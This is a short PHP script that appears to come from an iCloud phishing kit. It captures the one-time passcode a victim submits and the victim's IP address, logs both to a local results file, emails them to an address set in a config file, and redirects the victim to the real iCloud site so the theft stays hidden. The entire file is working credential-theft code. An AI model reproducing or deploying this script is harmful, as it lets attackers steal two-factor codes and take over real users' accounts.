<?php
$Cashout = getenv("REMOTE_ADDR");
$message .= "
+----/!\----<.![+] icloud  OTP [1]  [+]!.>---/!\----+
 [MAIL OTP]           : ".$_POST['otp']."
-------------------------------------------------
+----/!\----<.![+] IP   [+]!.>---/!\----+
https://geoiptool.com/en/?ip=".$_SERVER['REMOTE_ADDR']."
+----/!\----<. My Telegram  @ro0tM8n !.>---/!\----+>
\n";
$text = fopen('./rezlt.txt', 'a');
fwrite($text, $message);
include 'config.php';
mail("$email","icloud otp",$message);
header("Location: https://www.icloud.com/");
?>

